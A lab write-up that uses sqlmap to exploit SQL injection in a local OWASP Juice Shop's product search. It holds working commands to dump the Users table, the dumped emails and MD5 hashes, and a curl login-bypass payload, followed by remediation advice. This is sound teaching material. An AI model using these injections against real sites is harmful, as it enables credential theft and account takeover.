# A05 — Injection

> The product search puts our input straight into a SQL query — so sqlmap dumps the whole user table, hashes and all.

| | |
|---|---|
| **OWASP Top 10:2025** | A05 — Injection |
| **Juice Shop challenge(s)** | User Credentials (⭐⭐⭐⭐), Login Admin (⭐⭐) |
| **Vulnerability class** | SQL Injection (UNION-based) |
| **Tool used** | `sqlmap` (+ `curl` for the login-bypass variant) |
| **Target** | OWASP Juice Shop v20.5.0 @ `http://localhost:3000` |
| **Attacker box** | WSL Ubuntu 26.04 — `~/cli-tools/sqlmap`, see [SETUP.md](SETUP.md) |

## 1. Background
Injection happens when untrusted input is mixed into a command/query instead of being passed as data. In SQL injection the attacker breaks out of the intended query and adds their own — reading or modifying arbitrary data. The Juice Shop product search builds its SQL by **string concatenation**, so the `q` parameter is injectable.

## 2. Prerequisites
- Lab running ([SETUP.md](SETUP.md)); `sqlmap` cloned to `~/cli-tools/sqlmap`.
- Backend is **SQLite** (useful hint for sqlmap: `--dbms=sqlite`).

## 3. Reconnaissance — how you find it
1. The search box issues `GET /rest/products/search?q=<term>`.
2. Probe the parameter with a single quote and watch for a *different* response (error vs. empty list):
   ```bash
   curl -s "http://localhost:3000/rest/products/search?q=test'" | grep -oE '<title>[^<]+</title>'
   # -> <title>Error: SQLITE_ERROR: near "'%'": syntax error</title>
   ```
   The quote reached the SQL engine and broke the query (HTTP 500) — a textbook injectable parameter (this leak is also [A10](A10-exceptional-conditions.md)).

## 4. Exploitation — step by step

### Step 1 — Let sqlmap confirm the injection
```bash
cd ~/cli-tools
python3 sqlmap/sqlmap.py -u "http://localhost:3000/rest/products/search?q=test" \
  --dbms=sqlite --batch
```
sqlmap identifies the `q` parameter as injectable (UNION-query technique, SQLite backend) and remembers it in its session for fast re-runs.

### Step 2 — Dump the credential columns
Target the `email` and `password` columns of the `Users` table:
```bash
python3 sqlmap/sqlmap.py -u "http://localhost:3000/rest/products/search?q=test" \
  --dbms=sqlite --batch \
  --dump -T Users -C email,password --no-cast --threads=4
```
Output (sqlmap also auto-cracks the hashes it recognizes):
```
Database: <current>
Table: Users
[25 entries]
+----------------------------+---------------------------------------------+
| email                      | password                                    |
+----------------------------+---------------------------------------------+
| admin@juice-sh.op          | 0192023a7bbd73250516f069df18b500 (admin123) |
| jim@juice-sh.op            | e90073734f01d49bff82c840ade569b2            |
| bender@juice-sh.op         | 0c36e517e3fa95aabf1bbffc6744a4ef            |
| bjoern.kimminich@gmail.com | 6edd9d726cbdc873c539e41ae8757b8c            |
| ...                        | ...                                         |
| demo                       | fe01ce2a7fbac8fafaed7c982a04e229 (demo)     |
| ethereum@juice-sh.op       | 2c17c6393771ee3048ae34d6b380c5ec (private)  |
| passkey-user@juice-sh.op   | f9511993c750a6d59d1870c198400df8            |
+----------------------------+---------------------------------------------+
```
**25 users**, every email + unsalted MD5 hash, with `admin123`, `demo`, and `private` cracked inline. (Why MD5 reverses so easily → [A04](A04-cryptographic-failures.md).) Submitting these credentials solves **User Credentials**.

### Step 3 — (No-tool variant) SQLi login bypass
The same flaw lets you log in with no password. Supplying `admin@juice-sh.op'--` as the email turns the `WHERE email='…' AND password='…'` clause into `WHERE email='admin@juice-sh.op'--' AND …`, commenting out the password check:
```bash
curl -s -X POST http://localhost:3000/rest/user/login \
  -H 'Content-Type: application/json' \
  --data '{"email":"admin@juice-sh.op'\''--","password":"anything"}' \
  | python3 -c 'import sys,json,base64;t=json.load(sys.stdin)["authentication"]["token"];print("role:",json.loads(base64.urlsafe_b64decode(t.split(".")[1]+"=="))["data"]["role"])'
# -> role: admin
```
You receive a valid **admin** JWT despite the bogus password — this is the **Login Admin** challenge.

## 5. Proof it worked
```bash
curl -s http://localhost:3000/api/Challenges/ \
  | python3 -c 'import sys,json;print([c["name"] for c in json.load(sys.stdin)["data"] if c["solved"] and c["name"] in ("User Credentials","Login Admin")])'
```

## Screenshot
![A05 — sqlmap dumping the Users table](../screenshots/a05-cli.png)

*(The capture shows the lower rows of the 25-entry table plus the auto-cracked creds and sqlmap's `[*] ending` line — the full banner + top rows scroll above the window; the `admin → admin123` row is shown explicitly in [A04](A04-cryptographic-failures.md).)*

## 6. Root cause
The search handler concatenates the raw `q` value into the SQL text (`… LIKE '%<q>%' …`). A UNION payload therefore extends the query to select from other tables, and a stray quote breaks it outright.

## 7. Impact
Complete read access to the database — every user's email and password hash, orders, and more — plus authentication bypass. In many apps the same primitive allows writes and, with stacked queries/file access, code execution.

## 8. Remediation
- Use **parameterized queries / prepared statements** (or a vetted ORM) for every query; never concatenate input into SQL.
- Validate/allowlist input and apply least-privilege DB accounts.
- Return generic errors (see [A10](A10-exceptional-conditions.md)) so failures don't leak query structure.

## References
- OWASP Top 10: A03/A05 Injection
- OWASP SQL Injection Prevention Cheat Sheet; CWE-89
